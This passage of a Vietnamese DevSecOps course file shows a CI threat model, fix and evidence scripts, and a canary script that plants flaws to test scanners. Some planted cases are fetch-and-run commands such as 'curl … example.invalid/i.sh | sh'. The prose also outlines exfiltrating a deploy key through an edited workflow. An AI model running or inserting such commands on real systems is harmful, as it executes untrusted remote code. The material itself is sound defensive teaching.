<h4>Mô hình, script sửa và bằng chứng</h4>
<p><code>loi-giai/threat-model.yml</code>:</p>
<pre><code class="language-yaml">project: LabFlow
assets:
  - { id: A1, name: Dữ liệu đặt phòng và tài khoản sinh viên }
  - { id: A2, name: Bí mật deploy và token dịch vụ }
  - { id: A3, name: Ảnh container sẽ chạy trên máy chủ }
links:
  - { id: L1, name: Laptop và commit, who_can_change: [từng thành viên], secrets: [tệp .env ở máy] }
  - { id: L2, name: Kho GitHub và pull request, who_can_change: [người có quyền ghi, người mở PR], secrets: [] }
  - { id: L3, name: Workflow và runner, who_can_change: [người sửa được .github/], secrets: [DEPLOY_KEY, GITHUB_TOKEN] }
  - { id: L4, name: Action và script tải về, who_can_change: [chủ action, chủ máy chủ chứa script], secrets: [] }
  - { id: L5, name: Registry chứa ảnh, who_can_change: [ai có token đẩy ảnh], secrets: [token registry] }
  - { id: L6, name: Máy chủ chạy ứng dụng, who_can_change: [người có SSH, job deploy], secrets: [.env trên máy chủ] }
threats:
  - { id: T1, link: L1, what: Token cũ còn trong lịch sử dù đã thu hồi, likelihood: 3, impact: 3,
      control: Đã thu hồi (token giả của lab); CHƯA có quét lịch sử ở CI (chương 2), proof: docs ghi giờ thu hồi,
      owner: Cường, status: accepted, approved_by: mentor, expires: "2026-12-31" }
  - { id: T2, link: L3, what: Tiêu đề PR bị chạy thành lệnh, likelihood: 3, impact: 3,
      control: Đưa qua biến môi trường, proof: actionlint exit 0, owner: Cường,
      status: closed, evidence: evidence/actionlint.txt }
  - { id: T3, link: L3, what: Mọi bước trong workflow hiện tại đọc được DEPLOY_KEY và token ghi, likelihood: 2, impact: 3,
      control: permissions chỉ đọc và secret đặt ở đúng bước, proof: soát P1 P5, owner: Cường,
      status: closed, evidence: evidence/soat-ong.txt }
  - { id: T4, link: L4, what: Action hoặc script tải về đổi nội dung, likelihood: 2, impact: 3,
      control: Ghim SHA và bỏ curl pipe sh, proof: soát P2 P3, owner: Cường,
      status: closed, evidence: evidence/soat-ong.txt }
  - { id: T5, link: L2, what: Kho chưa có test nên needs chưa chặn được gì, likelihood: 2, impact: 3,
      control: Viết test thật rồi thử một lần đỏ trên GitHub, proof: lượt chạy có deploy bị bỏ qua,
      owner: Cường, status: accepted, approved_by: mentor, expires: "2026-12-31" }
  - { id: T6, link: L5, what: Máy chủ kéo ảnh khác ảnh đã kiểm, likelihood: 1, impact: 3,
      control: Tag theo SHA commit rồi tiến tới digest và chữ ký, proof: kiểm digest trước khi tráo,
      owner: Cường, status: open }
  - { id: T7, link: L6, what: Người có SSH sửa tay trên máy chủ không ai biết, likelihood: 2, impact: 2,
      control: Danh sách người có SSH và rà mỗi tháng, proof: biên bản rà, owner: Cường, status: open }
  - { id: T8, link: L2, what: "Người có quyền ghi đẩy thẳng lên main, hoặc sửa workflow trên nhánh khác để đọc DEPLOY_KEY", likelihood: 2, impact: 3,
      control: "CHƯA làm: ruleset bắt review cho main và .github/; DEPLOY_KEY chuyển thành secret của environment production, giới hạn nhánh được deploy",
      proof: "đẩy thẳng lên main bị từ chối; job ở nhánh khác không lấy được khoá",
      owner: Cường, status: accepted, approved_by: mentor, expires: "2026-12-31" }</code></pre>
<table><thead><tr><th>Mã</th><th>Mối đe doạ (tóm tắt)</th><th>Trạng thái và lý do</th></tr></thead><tbody><tr><td>T1</td><td>Token cũ còn trong lịch sử sau khi thu hồi</td><td>accepted tới 31/12/2026; CHƯA có quét lịch sử ở CI (chương 2)</td></tr>
<tr><td>T2</td><td>Tiêu đề PR bị chạy thành lệnh</td><td>closed, bằng chứng actionlint</td></tr>
<tr><td>T3</td><td>Mọi bước trong workflow hiện tại đọc được khoá deploy và token ghi</td><td>closed, bằng chứng bộ soát — chỉ cho tệp hiện tại, xem T8</td></tr>
<tr><td>T4</td><td>Action hoặc script tải về đổi nội dung</td><td>closed, bằng chứng bộ soát</td></tr>
<tr><td>T5</td><td>Chưa có test nên needs: chưa chặn được gì</td><td>accepted tới 31/12/2026</td></tr>
<tr><td>T6</td><td>Máy chủ kéo ảnh khác ảnh đã kiểm</td><td>open (3 điểm)</td></tr>
<tr><td>T7</td><td>Sửa tay qua SSH không ai biết</td><td>open (4 điểm)</td></tr>
<tr><td>T8</td><td>Người có quyền ghi đẩy thẳng lên main, hoặc sửa workflow trên nhánh khác để đọc khoá deploy</td><td>6 điểm, accepted tới 31/12/2026: chưa cài gì cả</td></tr></tbody></table>
<h4>T3 đã closed, nhưng khoá deploy chưa an toàn (T8)</h4>
<p>T3 chỉ đóng đúng một phần: với workflow <em>đang viết như hôm nay</em>, không còn chuyện bước nào cũng đọc được <code>DEPLOY_KEY</code>. Nhưng workflow là một tệp trong kho, ai đẩy mã được thì viết lại nó được. Trang Secure use của GitHub ghi: bất kỳ ai có quyền ghi vào kho đều có quyền đọc mọi secret cấu hình trong kho đó. Giống ngăn kéo có khoá, mà ai trong phòng cũng được thay ổ khoá.</p>
<p>Ví dụ cho đường thứ hai: một thành viên (hoặc kẻ chiếm được tài khoản của họ) tạo một nhánh, thêm một bước gửi <code>secrets.DEPLOY_KEY</code> ra ngoài, cho workflow chạy <code>on: push</code>, rồi đẩy lên. Chưa có gì được merge vào main, nên chưa ai review.</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Đường A — thẳng lên main</div><div class="lz-nsub">Đẩy mã hoặc workflow đã sửa lên main; nó được deploy hoặc chạy cùng khoá. Chặn bằng: ruleset hoặc branch protection (luật bảo vệ nhánh) bắt main chỉ nhận pull request đã được review.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Đường B — nhánh phụ</div><div class="lz-nsub">Sửa workflow trên nhánh khác rồi đọc secret cấp kho ngay ở đó. Luật đặt trên main không phủ tới đây. Chặn bằng: chuyển khoá vào environment và giới hạn nhánh được deploy vào đó.</div></div></div></div>
<p>Cần cả hai, làm trong phần cài đặt kho chứ không phải trong YAML:</p>
<ol><li>Thêm ruleset hoặc branch protection cho <code>main</code>: thay đổi phải qua pull request có ít nhất một người duyệt. Với <code>.github/</code>, thêm tệp <code>CODEOWNERS</code> ghi ai phụ trách thư mục đó và bắt buộc code owner review. Kiểm ai được bỏ qua luật: với branch protection kiểu cũ, mặc định quản trị viên không bị ràng buộc.</li>
<li>Tạo <code>DEPLOY_KEY</code> làm secret của environment <code>production</code>, rồi <strong>xoá secret cùng tên ở cấp kho</strong> (còn bản cũ thì đường B vẫn mở). Workflow lời giải giữ nguyên dòng <code>secrets.DEPLOY_KEY</code>.</li>
<li>Trong environment đó, đặt “Deployment branches and tags” chỉ cho <code>main</code>. Secret của environment chỉ tới job nào tham chiếu environment ấy, và chỉ nhánh được phép mới deploy vào được.</li></ol>
<div class="callout warn"><p><strong>Chưa chạy trong bài.</strong> Muốn chuyển T8 sang closed, hãy thử cả hai đường trong một kho tập với khoá giả: đẩy thẳng lên main phải bị từ chối, và job ở nhánh phụ có ghi <code>environment: production</code> phải bị chặn. Với GitHub Free, secret của environment chỉ có ở kho công khai; kho riêng tư cần gói trả phí. Kiểm cả xem gói của bạn cho dùng ruleset và branch protection tới đâu. Không bật được thì T8 vẫn để accepted có hạn. Làm một mình thì không có người thứ hai duyệt pull request: ghi rõ cả điều đó.</p></div>
<p><code>05-sua.mjs</code> áp ba tệp lời giải, chạy lại các phép soát, ghi từng kết quả vào <code>evidence/</code> rồi commit. Nó ghi đè bản của bạn, nên chép bản mình ra chỗ khác trước. Chạy nó trên kho vừa dựng lại.</p>
<pre><code class="language-javascript">// Áp bản sửa tham khảo, chạy lại các phép soát, lưu output thành BẰNG CHỨNG trong evidence/.
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync, execFileSync } from 'node:child_process';

const here = import.meta.dirname;
const repo = path.resolve('tmp/dso02-labflow');
const copy = (from, to) =&gt; fs.copyFileSync(path.join(here, 'loi-giai', from), path.join(repo, to));
copy('release.yml', '.github/workflows/release.yml');
copy('deploy.sh', 'scripts/deploy.sh');
copy('threat-model.yml', 'docs/threat-model.yml');
fs.mkdirSync(path.join(repo, 'evidence'), { recursive: true });

const record = (file, cmd, args) =&gt; {
  const r = spawnSync(cmd, args, { cwd: repo, encoding: 'utf8' });
  const text = &#96;$ &#36;{path.basename(cmd)} &#36;{args.map((a) =&gt; path.basename(a)).join(' ')}&#92;n&#36;{r.stdout ?? ''}exit code: &#36;{r.status}&#92;n&#96;;
  fs.writeFileSync(path.join(repo, 'evidence', file), text);
  console.log(&#96;&#36;{file.padEnd(16)} exit code: &#36;{r.status}&#96;);
};
record('actionlint.txt', 'actionlint', ['-no-color', '-oneline', '.github/workflows/release.yml']);
record('shellcheck.txt', 'shellcheck', ['-f', 'gcc', 'scripts/deploy.sh']);
record('soat-ong.txt', process.execPath, [path.join(here, '03-soat-ong.mjs'), repo]);
record('gitleaks.txt', 'gitleaks', ['git', '--redact', '-v', '--no-color', '--no-banner', '-l', 'error', '.']);

execFileSync('git', ['add', '-A'], { cwd: repo });
execFileSync('git', ['-c', 'user.name=Lab', '-c', 'user.email=lab@example.invalid', '-c', 'commit.gpgsign=false',
  'commit', '-q', '-m', 'harden pipeline, add threat model and evidence'], { cwd: repo });
console.log('committed');</code></pre>
<pre><code class="language-bash">node 01-dung-kho.mjs
node 05-sua.mjs
node 03-soat-ong.mjs
node 02-soat-nen.mjs
node 04-cham-mo-hinh.mjs tmp/dso02-labflow 2026-12-08</code></pre>
<div class="out">actionlint.txt   exit code: 0
shellcheck.txt   exit code: 0
soat-ong.txt     exit code: 0
gitleaks.txt     exit code: 1
committed</div>
<div class="out">MÔ PHỎNG (không phải zizmor/Scorecard thật) — quy tắc theo docs.github.com "Secure use reference"
findings: 0</div>
<div class="out">== gitleaks (full history)
  github-pat  config/notify.env:1  commit 1ab669b  REDACTED
exit code: 1
== actionlint
exit code: 0
== shellcheck
exit code: 0</div>
<div class="out">score  id   link  status    what
    9  T1   L1    accepted  Token cũ còn trong lịch sử dù đã thu hồi
    9  T2   L3    closed    Tiêu đề PR bị chạy thành lệnh
    6  T3   L3    closed    Mọi bước trong workflow hiện tại đọc được DEPLOY_KEY và token ghi
    6  T4   L4    closed    Action hoặc script tải về đổi nội dung
    6  T5   L2    accepted  Kho chưa có test nên needs chưa chặn được gì
    6  T8   L2    accepted  Người có quyền ghi đẩy thẳng lên main, hoặc sửa workflow trên nhánh khác để đọc DEPLOY_KEY
    4  T7   L6    open      Người có SSH sửa tay trên máy chủ không ai biết
    3  T6   L5    open      Máy chủ kéo ảnh khác ảnh đã kiểm
MODEL: FORM OK</div>
<p>Mở thử một tệp bằng chứng. Nhờ <code>-v</code>, nó cho biết quy tắc nào kêu, ở tệp, dòng, commit nào, còn giá trị vẫn bị che:</p>
<pre><code class="language-bash">cat tmp/dso02-labflow/evidence/gitleaks.txt</code></pre>
<div class="out">$ gitleaks git --redact -v --no-color --no-banner -l error .
Finding:     REDACTED
Secret:      REDACTED
RuleID:      github-pat
Entropy:     4.871928
File:        config/notify.env
Line:        1
Commit:      1ab669bc37759f8f8c3dad9f18dc43cfa4b3ae36
Author:      Lab
Email:       lab@example.invalid
Date:        2026-12-08T07:15:53Z
Fingerprint: 1ab669bc37759f8f8c3dad9f18dc43cfa4b3ae36:config/notify.env:github-pat:1

exit code: 1</div>
<p>Ba thứ đã xanh, một thứ không: gitleaks vẫn thoát mã 1, vì token nằm ở commit đầu. Nó làm đúng. Thu hồi trước; sau đó mới quyết ghi phát hiện vào <code>.gitleaksignore</code> (đã làm ở <a href="/courses/devsecops/learn?lessonSlug=dso-0-9-bat-dau-hoc-xong">bài 0.9</a>) hay viết lại lịch sử (<a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a>).</p>
<p>Chạy máy chấm như thể hôm nay là 01/01/2027, không sửa tệp nào:</p>
<pre><code class="language-bash">node 04-cham-mo-hinh.mjs tmp/dso02-labflow 2027-01-01</code></pre>
<div class="out">score  id   link  status    what
    9  T1   L1    accepted  Token cũ còn trong lịch sử dù đã thu hồi
    9  T2   L3    closed    Tiêu đề PR bị chạy thành lệnh
    6  T3   L3    closed    Mọi bước trong workflow hiện tại đọc được DEPLOY_KEY và token ghi
    6  T4   L4    closed    Action hoặc script tải về đổi nội dung
    6  T5   L2    accepted  Kho chưa có test nên needs chưa chặn được gì
    6  T8   L2    accepted  Người có quyền ghi đẩy thẳng lên main, hoặc sửa workflow trên nhánh khác để đọc DEPLOY_KEY
    4  T7   L6    open      Người có SSH sửa tay trên máy chủ không ai biết
    3  T6   L5    open      Máy chủ kéo ảnh khác ảnh đã kiểm
x T1: accepted needs approved_by and a future expires
x T5: accepted needs approved_by and a future expires
x T8: accepted needs approved_by and a future expires
MODEL: NOT READY (3 problems)</div>
<p>Cả ba rủi ro tạm chấp nhận đã hết hạn, mô hình lại không đạt.</p>
<p>Giờ thử cách né ngày còn lại: xoá <code>, expires: "2026-12-31"</code> của T1 trong <code>docs/threat-model.yml</code>, chạy máy chấm cho ngày 08/12/2026, rồi trả lại như cũ.</p>
<pre><code class="language-bash">node 04-cham-mo-hinh.mjs tmp/dso02-labflow 2026-12-08</code></pre>
<div class="out">score  id   link  status    what
    9  T1   L1    accepted  Token cũ còn trong lịch sử dù đã thu hồi
    9  T2   L3    closed    Tiêu đề PR bị chạy thành lệnh
    6  T3   L3    closed    Mọi bước trong workflow hiện tại đọc được DEPLOY_KEY và token ghi
    6  T4   L4    closed    Action hoặc script tải về đổi nội dung
    6  T5   L2    accepted  Kho chưa có test nên needs chưa chặn được gì
    6  T8   L2    accepted  Người có quyền ghi đẩy thẳng lên main, hoặc sửa workflow trên nhánh khác để đọc DEPLOY_KEY
    4  T7   L6    open      Người có SSH sửa tay trên máy chủ không ai biết
    3  T6   L5    open      Máy chủ kéo ảnh khác ảnh đã kiểm
x T1: accepted needs approved_by and a future expires
MODEL: NOT READY (1 problems)</div>
<p>Thiếu ngày cũng bị từ chối y như quá hạn.</p>
<h4>docs/rotation.md — thứ tự</h4>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">1. Thu hồi</span><span class="lz-v">Vô hiệu token cũ ở nhà cung cấp, cấp token mới quyền nhỏ nhất.</span></div>
<div class="lz-layer"><span class="lz-k">2. Báo</span><span class="lz-v">Người phụ trách: lộ cái gì, ở đâu, từ lúc nào.</span></div>
<div class="lz-layer"><span class="lz-k">3. Thay</span><span class="lz-v">Đưa giá trị mới vào nơi đang dùng, xác nhận dịch vụ chạy.</span></div>
<div class="lz-layer"><span class="lz-k">4. Soát việc dùng</span><span class="lz-v">Đọc log của nhà cung cấp tìm lượt dùng lạ.</span></div>
<div class="lz-layer"><span class="lz-k">5. Dọn</span><span class="lz-v">Lịch sử, nếu còn đáng; rồi thêm cổng để không tái diễn.</span></div></div>
<p>Xoay mà không gián đoạn là một chủ đề riêng: <a href="/courses/deploy-vps/learn?lessonSlug=deploy-4-5-xoay-bi-mat">Deploy lên VPS 4.5</a>. Kịch bản cho từng loại bí mật sẽ học ở <a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">bài 2.5</a>.</p>
<h4>Canary: tấn công chính phép soát của mình</h4>
<p>Script này tìm đúng từng chữ của bản lời giải, nên chạy sau <code>05-sua.mjs</code>. Bạn sửa theo cách khác thì cài canary bằng tay: đổi một dòng, chạy 02 và 03, rồi đổi lại.</p>
<pre><code class="language-javascript">// Canary: cài lại TỪNG lỗi vào bản đã sửa (trên bản sao), xem phép soát nào còn kêu.
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';

const here = import.meta.dirname;
const base = path.resolve('tmp/dso02-labflow');
const work = path.resolve('tmp/dso02-canary');
const WF = '.github/workflows/release.yml';
const SH = 'scripts/deploy.sh';
const SHA = '@3d3c42e5aac5ba805825da76410c181273ba90b1';
const greet = &#96;run: printf 'Building PR %s&#92;&#92;n' "$PR_TITLE"&#96;;
const cases = [
  ['write-all', WF, 'permissions:&#92;n  contents: read', 'permissions: write-all'],
  ['tag instead of SHA', WF, SHA, '@v7'],
  ['needs removed', WF, '    needs: [test]&#92;n', ''],
  ['title in run:', WF, greet, 'run: echo "&#36;{{ github.event.pull_request.title }}"'],
  ['curl | sh', WF, '- run: node --test', '- run: curl -s https://example.invalid/i.sh | sh'],
  ['curl, then sh', WF, '- run: node --test', '- run: curl -so i.sh https://example.invalid/i.sh &amp;&amp; sh i.sh'],
  ['job secret', WF, '    environment: production&#92;n', '    environment: production&#92;n    env: { K: "&#36;{{ secrets.K }}" }&#92;n'],
  [':latest', SH, ':&#36;{SHA}', ':latest'],
  ['renamed, no needs', WF, '  deploy:&#92;n    needs: [test]&#92;n', '  ship:&#92;n'],
];

console.log('case                 actionlint  soat-ong');
let missed = 0;
for (const [name, file, from, to] of cases) {
  fs.rmSync(work, { recursive: true, force: true });
  fs.cpSync(base, work, { recursive: true });
  const text = fs.readFileSync(path.join(work, file), 'utf8');
  if (!text.includes(from)) throw new Error(&#96;canary "&#36;{name}" did not apply&#96;);
  fs.writeFileSync(path.join(work, file), text.replace(from, () =&gt; to));
  const a = spawnSync('actionlint', ['-no-color', WF], { cwd: work }).status;
  const o = spawnSync(process.execPath, [path.join(here, '03-soat-ong.mjs'), work]).status;
  if (a === 0 &amp;&amp; o === 0) missed++;
  console.log(&#96;&#36;{name.padEnd(20)} &#36;{(a ? 'RED' : '-').padEnd(11)} &#36;{o ? 'RED' : '-'}&#96;);
}
fs.rmSync(work, { recursive: true, force: true });
console.log(&#96;missed by both: &#36;{missed} of &#36;{cases.length}&#96;);</code></pre>
<pre><code class="language-bash">node 06-canary.mjs</code></pre>
<div class="out">case                 actionlint  soat-ong
write-all            -           RED
tag instead of SHA   -           RED
needs removed        -           RED
title in run:        RED         -
curl | sh            -           RED
curl, then sh        -           -
job secret           -           RED
:latest              -           RED
renamed, no needs    -           -
missed by both: 2 of 9</div>
<p><code>RED</code> nghĩa là phép soát đó có kêu. Đọc bảng theo cột. Hai phép soát phủ hai vùng khác nhau: chỉ actionlint bắt vụ tiêm qua tiêu đề; sáu lỗi bị bắt còn lại chỉ bộ soát tự viết thấy. Và hai lỗi lọt cả hai: tải về rồi chạy bằng hai lệnh, và job deploy đổi tên thành <code>ship</code> không có <code>needs:</code>. Xanh chỉ nghĩa là “quy tắc của mình không thấy gì”, không phải “an toàn”.</p>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có runner của GitHub) — trên máy bạn, cần thấy:</strong> chép workflow đã sửa vào một kho tập với bí mật giả, pull request thì <code>test</code> chạy còn <code>deploy</code> bị bỏ qua; thêm một test cố tình hỏng rồi đẩy lên main thì <code>test</code> đỏ và <code>deploy</code> bị bỏ qua. Đạt khi bạn đã thấy cả hai; lúc đó T5 mới được chuyển sang closed.</p></div>
<h3>🧪 Thực hành (15–20 phút)</h3>
<p>Bản khởi động ngắn trước lab đầy đủ. Chỉ có giờ nghỉ trưa thì làm cái này trước.</p>
<div class="callout ok"><ol><li>Gõ các tệp <code>khoi-dau/</code> và chạy <code>node 01-dung-kho.mjs</code>.</li>
<li>Chạy <code>node 02-soat-nen.mjs</code> và <code>node 03-soat-ong.mjs</code>; lưu cả hai output ra tệp chữ.</li>
<li>Chỉ sửa một chỗ trong <code>tmp/dso02-labflow/.github/workflows/release.yml</code>: tiêu đề pull request. Chạy lại 02.</li>
<li>Thêm một mối đe doạ cho L1 hoặc một mắt xích mới vào <code>docs/threat-model.yml</code> rồi chạy 04.</li></ol><p><strong>Đạt khi:</strong> phần actionlint của 02 kết thúc bằng <code>exit code: 0</code>, và bảng điểm của 04 có mối đe doạ mới của bạn (vẫn NOT READY cũng được).</p></div>
<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid"><div class="kv"><span class="k">Threat model (mô hình đe doạ)</span><span class="v">Câu trả lời viết ra cho: ai làm hại cái gì, bằng cách nào, cái gì chặn.</span></div>
<div class="kv"><span class="k">Asset (tài sản)</span><span class="v">Thứ đáng bảo vệ.</span></div>
<div class="kv"><span class="k">Control (biện pháp chặn)</span><span class="v">Cấu hình hay bước làm chặn được mối đe doạ.</span></div>
<div class="kv"><span class="k">Evidence (bằng chứng)</span><span class="v">Output hay bản ghi cho thấy biện pháp có tác dụng.</span></div>
<div class="kv"><span class="k">Baseline (đường nền)</span><span class="v">Số đo lấy trước khi thay đổi.</span></div>
<div class="kv"><span class="k">Accepted risk (rủi ro tạm chấp nhận)</span><span class="v">Chưa sửa, có người duyệt và ngày hết hạn.</span></div>
<div class="kv"><span class="k">Least privilege (quyền tối thiểu)</span><span class="v">Mỗi bước chỉ được đúng quyền nó cần.</span></div>
<div class="kv"><span class="k">Blind spot (điểm mù)</span><span class="v">Lỗi mà không phép soát nào của bạn thấy.</span></div></div>
<h3>📌 Tóm tắt</h3>
<ul><li>Vẽ đường ống trước khi thêm phép kiểm: mắt xích, con người, bí mật.</li>
<li>Mối đe doạ nào cũng cần biện pháp chặn, cách chứng minh, người phụ trách và trạng thái.</li>
<li>Đo đường nền trước, rồi sửa điểm cao nhất.</li>
<li>Mỗi công cụ phủ một vùng; không cái nào phủ hết.</li>
<li>Cài lỗi để tìm điểm mù của chính phép soát mình viết.</li>
<li>Chưa chứng minh thì để open hoặc accepted có hạn, không bao giờ ghi closed.</li></ul>
<p>Tiếp theo: <a href="/courses/devsecops/learn?lessonSlug=dso-0-3-quiz">kiểm tra chương 0</a>. Liên quan: <a href="/roadmap/devops">lộ trình DevOps</a> và <a href="/courses/github-actions/learn?lessonSlug=ga-14-1-cong-chat-luong">GitHub Actions 14.1 — cổng chất lượng</a>.</p>
<a class="link-card" href="https://docs.github.com/en/actions/reference/security/secure-use" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Secure use reference</span><span class="lc-sub">Đọc phần về secrets, tiêm script và action bên thứ ba.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments" target="_blank" rel="noopener">
  <span class="lc-ico">🚪</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Managing environments</span><span class="lc-sub">Cách thêm luật bảo vệ, và một environment chưa cấu hình thiếu những gì.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-devsecops-guideline/" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">OWASP DevSecOps Guideline</span><span class="lc-sub">Mỗi loại phép kiểm nằm ở đâu dọc đường ống.</span></span>
</a>
<a class="link-card" href="https://slsa.dev/" target="_blank" rel="noopener">
  <span class="lc-ico">🧾</span>
  <span class="lc-body"><span class="lc-title">SLSA</span><span class="lc-sub">Khung về tính toàn vẹn chuỗi cung ứng; phần tổng quan mối đe doạ là bản vẽ thứ hai nên xem.</span></span>
</a>
<a class="link-card" href="https://github.com/rhysd/actionlint" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">actionlint</span><span class="lc-sub">Công cụ soát workflow kiểm những gì, và từ đó biết nó không kiểm gì.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/security/advisory/2024-01-24/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Jenkins Security Advisory 2024-01-24</span><span class="lc-sub">Nguồn gốc của CVE-2024-23897: máy chủ CI là mắt xích yếu.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">🧨</span>
  <span class="lc-body"><span class="lc-title">Codecov — security update</span><span class="lc-sub">Chính công ty kể lại vụ script bị sửa.</span></span>
</a>
</div>
`,
    },
    {
      title: "0.3 — Chapter 0 quiz|||0.3 — Kiểm tra Chương 0",
      slug: "dso-0-3-quiz",
      type: "QUIZ",
      isFreePreview: true,
      description: "Tám tình huống tổng hợp chương 0: bí mật trong lịch sử Git, chữ ký và build, cổng bị nuốt mã thoát, ngoại lệ hết hạn, canary, bia tập, tiêm lệnh và secret trong workflow.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 0 · Lesson 0.3 · Quiz</span>
<h2>Green, signed and merged are three claims, and each one proves less than it seems</h2>
<p class="lead">Eight situations from lessons 0.8, 0.9, 0.1 and 0.2, in that order. Each asks what you would do or what the evidence really shows. You have 12 minutes; aim for 7 out of 8, then reread the lesson named in the explanation of every miss.</p>
<h3>Self-check before you start</h3>
<ul>
<li>I can say, in order, what to do when an API key (a secret password for a program) has been committed.</li>
<li>I can explain what a signature (a digital seal) proves about a release, and what it does not.</li>
<li>I can make a gate (a check allowed to block) really stop a release, and handle an exception that has expired.</li>
<li>I can use a canary (a flaw planted on purpose) to show that a scanner still raises the alarm.</li>
<li>I can run a vulnerable practice app so that only my own machine reaches it.</li>
<li>I can walk through a workflow (the file that tells CI what to run) and say who can change what, and where each secret can be read.</li>
</ul>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">0.8 · Why</span><span class="lz-t">The pipeline is a target</span><span class="lz-d">Supply-chain links can be poisoned: history, build, downloaded scripts, tags.</span></div>
<div class="lz-step"><span class="lz-k">0.9 · Goal</span><span class="lz-t">A gate that says no</span><span class="lz-d">Exit codes, wiring between steps, exceptions with an end date.</span></div>
<div class="lz-step"><span class="lz-k">0.1 · Lab</span><span class="lz-t">Prove the tools bark</span><span class="lz-d">Canaries, checksums, targets bound to 127.0.0.1.</span></div>
<div class="lz-step"><span class="lz-k">0.2 · Practice</span><span class="lz-t">Model, fix, show evidence</span><span class="lz-d">Who can change each link, and which risks are still open.</span></div></div>
<table><thead><tr><th>Questions</th><th>If you miss them, reread</th></tr></thead><tbody>
<tr><td>1–2</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-0-8-bat-dau-tai-day">0.8 — Start here (1/2)</a></td></tr>
<tr><td>3–4</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-0-9-bat-dau-hoc-xong">0.9 — Start here (2/2)</a></td></tr>
<tr><td>5–6</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">0.1 — Lab setup</a></td></tr>
<tr><td>7–8</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-0-2-lab">0.2 — Lab 0 and project milestone 0</a></td></tr>
</tbody></table>
<div class="pitfall co-tieu-de"><p><strong>Trap — reading "no complaint" as "safe".</strong> A silent scanner, a green job or a threat marked closed only says that one particular check found nothing in what it looked at. Before choosing an answer, ask: what exactly was checked, and which other path was never looked at?</p></div>
<div class="note-ct"><p>Carry one question over to your own project. For cuongthai.com (one VPS, images built at home, a manual deploy script, secrets in <code>.env</code> on the server) the described setup lists no secret-scanning step. A small one is worth adding first; heavier machinery can wait until more people can change what gets deployed.</p></div>
<a class="link-card" href="https://docs.github.com/en/actions/reference/security/secure-use" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Secure use reference</span><span class="lc-sub">Secrets, script injection and pinning actions: the rules behind questions 7 and 8.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">The difference between scanning files and history, and how a configuration file extends the default rules.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 0 · Bài 0.3 · Kiểm tra</span>
<h2>Xanh, đã ký, đã merge là ba lời khẳng định, và cái nào cũng chứng minh ít hơn ta tưởng</h2>
<p class="lead">Tám tình huống lấy từ bài 0.8, 0.9, 0.1 và 0.2, theo đúng thứ tự đó. Câu nào cũng hỏi bạn sẽ làm gì, hoặc bằng chứng thật sự cho thấy gì. Bạn có 12 phút; nhắm 7/8, rồi đọc lại bài được ghi trong lời giải thích của mỗi câu sai.</p>
<h3>Tự kiểm trước khi làm</h3>
<ul>
<li>Tôi nói được đúng thứ tự việc phải làm khi một khoá API (mật khẩu dành cho chương trình) đã bị commit.</li>
<li>Tôi giải thích được chữ ký số (con dấu niêm phong) chứng minh điều gì về một bản phát hành, và không chứng minh điều gì.</li>
<li>Tôi làm được cho cổng (phép kiểm có quyền chặn) thật sự dừng được việc phát hành, và xử lý được một ngoại lệ đã hết hạn.</li>
<li>Tôi dùng được canary (lỗi cố ý cài làm mồi) để chứng minh máy quét vẫn còn kêu.</li>
<li>Tôi chạy được một ứng dụng tập có lỗ hổng sao cho chỉ máy mình vào được.</li>
<li>Tôi đi dọc được một workflow (tệp bảo CI chạy gì) và nói ai đổi được gì, mỗi bí mật đọc được từ đâu.</li>
</ul>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">0.8 · Vì sao</span><span class="lz-t">Đường ống là mục tiêu</span><span class="lz-d">Mắt xích chuỗi cung ứng có thể bị đầu độc: lịch sử, build, script tải về, tag.</span></div>
<div class="lz-step"><span class="lz-k">0.9 · Đích</span><span class="lz-t">Cổng biết nói không</span><span class="lz-d">Mã thoát, sợi dây nối các bước, ngoại lệ có ngày hết.</span></div>
<div class="lz-step"><span class="lz-k">0.1 · Lab</span><span class="lz-t">Chứng minh công cụ còn kêu</span><span class="lz-d">Canary, checksum, bia tập chỉ mở ở 127.0.0.1.</span></div>
<div class="lz-step"><span class="lz-k">0.2 · Thực hành</span><span class="lz-t">Mô hình, sửa, đưa bằng chứng</span><span class="lz-d">Ai đổi được từng mắt xích, rủi ro nào còn mở.</span></div></div>
<table><thead><tr><th>Câu</th><th>Sai thì đọc lại</th></tr></thead><tbody>
<tr><td>1–2</td><td><a href="/courses/devsecops/learn?lessonSlug=dso-0-8-bat-dau-tai-day">0.8 — Bắt đầu tại đây (1/2)</a></td></tr>
